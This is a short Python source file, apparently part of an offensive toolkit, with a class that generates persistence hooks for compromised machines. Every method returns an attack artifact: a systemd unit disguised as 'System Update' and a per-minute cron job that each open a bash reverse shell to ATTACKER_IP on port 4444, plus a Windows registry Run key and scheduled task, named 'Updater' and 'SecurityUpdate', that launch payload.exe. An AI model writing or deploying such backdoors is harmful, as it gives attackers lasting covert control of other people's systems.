from utils.logger import log_info, log_error, log_warning

class PersistenceAdv:
    def __init__(self, target_os):
        self.target_os = target_os

    def generate_persistence_hook(self, method="systemd"):
        if self.target_os == "linux":
            if method == "systemd":
                return """
                [Unit]
                Description=System Update
                [Service]
                ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
                [Install]
                WantedBy=multi-user.target
                """
            elif method == "cron":
                return "(crontab -l; echo '* * * * * /bin/bash -c \"bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\"') | crontab -"
        elif self.target_os == "windows":
            if method == "registry":
                return "reg add HKcu\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d \"C:\\Windows\\System32\\cmd.exe /c payload.exe\" /f"
            elif method == "scheduler":
                return "schtasks /create /sc minute /mo 5 /tn \"SecurityUpdate\" /tr \"C:\\path\\to\\payload.exe\""
        return ""
